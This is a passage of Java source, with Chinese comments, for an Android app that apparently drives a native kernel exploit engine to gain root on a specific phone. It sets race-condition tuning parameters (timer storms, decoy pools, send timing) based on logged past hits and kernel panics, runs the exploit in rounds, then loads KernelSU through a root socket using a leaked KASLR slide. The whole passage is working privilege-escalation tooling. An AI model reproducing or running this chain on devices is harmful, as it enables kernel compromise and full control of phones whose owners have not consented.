            log(String.format(Locale.US, "[*] KSU 加载耗时 %.1fs", (System.nanoTime() - tKs) / 1e9));
            if (ksOk)
                log("[+] 提权成功");
            else {
                log("[-] root 拿到了，但 KSU 没加载成功（看上面输出）；此时划卡片前先别清后台");
                dumpPstore();
            }
        } else {
            log("[-] 本轮未成功。完整日志在 /sdcard/Android/data/"
                    + getPackageName() + "/files/chain_round_1.log");
            log("[-] 若日志末尾出现 FAILSTOP / PAUSE_RETAIN / STAGEB_GATE_MISSED，"
                    + "内核状态已被污染，请先重启手机再点一次（不要连点）。");
        }
        closeFileLog();
        engine = null;
        long usedMs = runStartedAt > 0L
                ? SystemClock.elapsedRealtime() - runStartedAt : 0L;
        running = false;
        ticker.removeCallbacks(tickRunnable);
        uiBusy(false);
        holdAwake(false);
        postStateChip(ok
                        ? String.format(java.util.Locale.US, "● 成功 · %.2fs", usedMs / 1000.0)
                        : String.format(java.util.Locale.US, "● 失败 · %.1fs", usedMs / 1000.0),
                ok ? 0xff088353 : 0xffd83442,
                ok ? 0xffeef7f1 : 0xfffdeef0);
        runOnUiThread(new Runnable() {
            public void run() { updateFooter(); }
        });
    }

    private boolean runRound(int idx, int portShift, int delay) throws Exception {
        File ext = getExternalFilesDir(null);
        File lf = new File(ext == null ? getFilesDir() : ext, "chain_round_" + idx + ".log");
        // 引擎跑的时候不做任何磁盘 I/O（1.02 就是这样）：日志先攒内存，
        // 跑完/崩了之后一次性落盘，避免 /sdcard 的 FUSE 写把 PCP/slab 时序搅乱
        final StringBuilder rl = new StringBuilder();
        String head = "========== 第 " + idx + "/" + MAX_ROUNDS + " 轮 portShift=" + portShift
                + " delay=" + delay + " ==========";
        rl.append(head).append('\n');
        log(head);

        ProcessBuilder pb = new ProcessBuilder(
                enginePath(),
                "--profile", profileFile().getAbsolutePath(),
                "--helper", helperFile().getAbsolutePath(),
                "--marker", markerFile().getAbsolutePath());
        Map<String, String> env = pb.environment();
        env.clear();
        env.put("PORT_SHIFT", String.valueOf(portShift));
        env.put("DELAY_US", String.valueOf(delay));
        env.put("GATE_ATTEMPTS", "32");
        env.put("GATE_MISS_ABORT", "32");
        env.put("STORM_TIMERS", String.valueOf(STORM_TIMERS));
        // 引擎里风暴提前量的下限（默认 15ms）。qslot 窗口改自适应后，lead 由
        // est(风暴装表) + send_before + 窗口 + 6ms 决定，这个下限只在 Stage A
        // （没有 qslot 钩子，窗口走 6ms 分支）时才起作用 → 压到 8ms。
        env.put("STORM_LEAD_US", "8000");
        // 风暴基准 send_before：引擎每次 attempt 会在基准上叠加 16 档扫描
        // {0,+10,-10,+20,-20,...,+80,+100,+120}us（第 15、31 次 = +100）。
        // 回看历次 storm 阶段命中的 attempt 号，换算出的 send_before 是：
        // 1.54 StageB a=15 → 180、1.60 StageB a=31 → 180、1.61 StageB/StageC a=31 → 180、
        // 1.50 StageB a=32 → 200、1.50/1.55 StageC a=26 → 140（1.55 StageB a=8 → 125）。
        // 也就是甜点恒在 180us 附近，而基准 80us 只靠第 15/31 次那一档去碰 → 命中率被压到 1/32。
        // 把基准抬到 180，扫描区间就变成 180±(+90/-70)，每次 attempt 都落在甜点附近。
        // 1.86: 命中值分布（1.83~1.85 的 7 次命中）：60/110/120/120/140/160/180，
        // 而基准 200 那一档一次没中。基准下调到 150，配合引擎里 bias 步进
        // 改成 -10us/次、下限 -50，前 5 次 attempt 的 send_before 依次是
        // 150/120/90/60/30，直接压在甜点上。
        env.put("STORM_SEND_BEFORE_US", "150");
        // 1.90: decoy 池 2048 → 1024（1.87 的 0.4s 恐慌已确认是 dupACK 快重传往
        // 挂过悬空节点的 OOO 树里插新段，与对数无关；1.88 删掉快重传后 2048 稳定）。
        // 三阶段的 prep+arm+fire 各从 ~0.13s 降到 ~0.07s。若命中率或 LEAK 变差，
        // 改回 2048 即可（引擎侧 DECOY_PAIRS 环境变量优先）。
        // 2.03 回退 2.02 的 decoy 576（内核 panic），回到 2.01 的 640。
        env.put("DECOY_PAIRS", "640");
        // COOL_MS 默认 100ms/次（上游默认），1.02 成功那版设的是 0 → 每次 attempt 白白多等 100ms。
        // 1.40 试过 30 后「移交 KSU 那步 panic」只有一次样本，1.51 单变量回 0 重验；若复现再退。
        env.put("COOL_MS", "0");
        env.put("UAR_EXIT_AFTER_DONE", "1");
        pb.redirectErrorStream(true);
        pb.directory(getFilesDir());

        Process p = pb.start();
        engine = p;
        boolean ok = false;
        long t0 = System.nanoTime();
        BufferedReader br = new BufferedReader(
                new InputStreamReader(p.getInputStream(), "UTF-8"));
        try {
            String line;
            while ((line = br.readLine()) != null) {
                double sec = (System.nanoTime() - t0) / 1e9;
                // 1.96: 时间戳改成秒（`[ 0.004s]`），和整轮/总耗时那种「秒」
                // 口径统一。
                String shown = String.format(Locale.US, "[%6.3fs] %s", sec, line);
                rl.append(shown).append('\n');
                log(shown);
                if (line.contains("UMH_HELPER_DONE=1"))
                    ok = true;
            }
        } catch (Throwable t) {
            if (!stopReq)
                throw t;
        } finally {
            try { br.close(); } catch (Throwable ignored) { }
        }
        try { p.waitFor(); } catch (Throwable ignored) { }
        if (engine == p)
            engine = null;
        dumpRoundLog(lf, rl);
        return ok;
    }

    /** 跑完把整轮日志写到外部目录（方便 adb 取） */
    private void dumpRoundLog(File f, StringBuilder rl) {
        FileOutputStream fo = null;
        try {
            File p = f.getParentFile();
            if (p != null) p.mkdirs();
            fo = new FileOutputStream(f);
            fo.write(rl.toString().getBytes("UTF-8"));
            fo.flush();
        } catch (Throwable ignored) {
        } finally {
            if (fo != null) try { fo.close(); } catch (Throwable ignored) { }
        }
    }

    /** 运行期间：前台服务 + 屏幕常亮 + partial wakelock，避免切后台/锁屏被系统杀掉 */
    private void holdAwake(boolean on) {
        if (on) {
            try {
                startForegroundService(new Intent(this, GuardService.class));
            } catch (Throwable t) {
                log("[!] 前台服务异常：" + t);
            }
            try {
                PowerManager pm = getSystemService(PowerManager.class);
                if (pm != null) {
                    wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "k90max:uar");
                    wakeLock.setReferenceCounted(false);
                    wakeLock.acquire(30 * 60 * 1000L);
                }
            } catch (Throwable t) {
                log("[!] WakeLock 异常：" + t);
            }
            runOnUiThread(new Runnable() {
                public void run() {
                    try {
                        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
                    } catch (Throwable ignored) { }
                }
            });
        } else {
            runOnUiThread(new Runnable() {
                public void run() {
                    try {
                        getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
                    } catch (Throwable ignored) { }
                }
            });
            if (wakeLock != null) {
                try { wakeLock.release(); } catch (Throwable ignored) { }
                wakeLock = null;
            }
            try {
                stopService(new Intent(this, GuardService.class));
            } catch (Throwable ignored) { }
        }
    }

    @Override
    public void onBackPressed() {
        if (running) {
            Toast.makeText(this, "正在跑，别退出也别划掉卡片——等它跑完", Toast.LENGTH_SHORT).show();
            return;
        }
        super.onBackPressed();
    }

    private void uiBusy(final boolean busy) {
        runOnUiThread(new Runnable() {
            public void run() {
                runBtn.setEnabled(!busy);
            }
        });
    }

    // ---------------- root 通道 ----------------

    /** 连 <marker>.sock，发一条命令，读回输出；失败返回 null */
    private String rootExec(String cmd) {
        LocalSocket s = new LocalSocket();
        try {
            s.connect(new LocalSocketAddress(sockPath(),
                    LocalSocketAddress.Namespace.FILESYSTEM));
            OutputStream os = s.getOutputStream();
            os.write((cmd + "\n").getBytes("UTF-8"));
            os.flush();
            InputStream in = s.getInputStream();
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            byte[] b = new byte[4096];
            int n;
            while ((n = in.read(b)) > 0)
                bo.write(b, 0, n);
            return new String(bo.toByteArray(), "UTF-8");
        } catch (Throwable t) {
            return null;
        } finally {
            try { s.close(); } catch (Throwable ignored) { }
        }
    }

    /** 把上次内核 panic 的 pstore 记录尾巴打出来（只有 root 能读） */
    private void dumpPstore() {
        String out = rootExec("for f in /sys/fs/pstore/console-ramoops* /sys/fs/pstore/dmesg-ramoops*;"
                + " do if [ -f \"$f\" ]; then echo \"== $f\"; tail -c 3000 \"$f\"; fi; done");
        if (out == null || out.trim().length() == 0) {
            log("（/sys/fs/pstore 里没有上次崩溃记录）");
            return;
        }
        log("[*] 上次崩溃内核日志（pstore）：");
        for (String ln : out.split("\n"))
            log("    " + ln);
    }

    /** 读文件最后 maxLines 行（读不到返回 null） */
    private String tailFile(File f, int maxLines) {
        if (!f.isFile())
            return null;
        StringBuilder sb = new StringBuilder();
        java.io.BufferedReader br = null;
        try {
            br = new java.io.BufferedReader(new java.io.InputStreamReader(
                    new java.io.FileInputStream(f), "UTF-8"));
            java.util.ArrayDeque<String> dq = new java.util.ArrayDeque<String>();
            String ln;
            while ((ln = br.readLine()) != null) {
                dq.addLast(ln);
                if (dq.size() > maxLines)
                    dq.removeFirst();
            }
            for (String s : dq)
                sb.append(s).append('\n');
        } catch (Throwable t) {
            return null;
        } finally {
            if (br != null) try { br.close(); } catch (Throwable ignored) { }
        }
        return sb.toString();
    }

    /** 启动时把上一次（可能崩溃前）ksuload 的日志尾巴贴出来 */
    private void showPrevKsuLog() {
        File f = new File(getFilesDir(), "ksuload.log");
        String t = tailFile(f, 45);
        if (t == null || t.trim().length() == 0)
            return;
        log("[*] 上次 ksuload 日志（末尾）：");
        for (String ln : t.split("\n"))
            log("    " + ln);
    }

    /** 在 root 通道里把 KSU 模块加载进去；成功返回 true（RESULT=LOADED / ALREADY_LOADED 或 /proc/modules 里有 kernelsu） */
    private boolean loadKsuNow() {
        File files = getFilesDir();
        // 引擎在 StageA 后把 KASLR slide 写进 <marker>.slide，ksuload 拿它把
        // 模块里的 UND 符号改成 ABS 地址（不然 GKI 的 ksymtab 里查不到 → ENOENT）
        String slideFile = markerFile().getAbsolutePath() + ".slide";
        String klog = files.getAbsolutePath() + "/ksuload.log";
        String cmd = "sh -c 'rm -f " + klog + "; mkdir -p /data/local/tmp && cp "
                + files.getAbsolutePath() + "/ksu.ko /data/local/tmp/ksu.ko"
                + " && chmod 644 /data/local/tmp/ksu.ko"
                + " && K90_LOG=" + klog + " " + files.getAbsolutePath() + "/ksuload "
                + slideFile + " /data/local/tmp/ksu.ko'";
        log("$ 自动移交 KSU");
        String out = rootExec(cmd);
        if (out == null) {
            log("[-] 连不上 root 守护进程");
            return false;
        }
        out = out.trim();
        boolean ok = out.contains("RESULT=LOADED") || out.contains("RESULT=ALREADY_LOADED");
        if (out.length() > 0)
            for (String ln : out.split("\n"))
                log(ln);
        String mods = rootExec("cat /proc/modules");
        if (mods != null) {
            for (String ln : mods.split("\n"))
                if (ln.contains("kernelsu") || ln.contains("ksufd")) {
                    log("[*] " + ln);
                    ok = true;
                }
        }
        if (!ok) {
            String chk = rootExec("test -d /sys/module/kernelsu && echo YES");
            if (chk != null && chk.contains("YES"))
                ok = true;
        }
        return ok;
    }
}
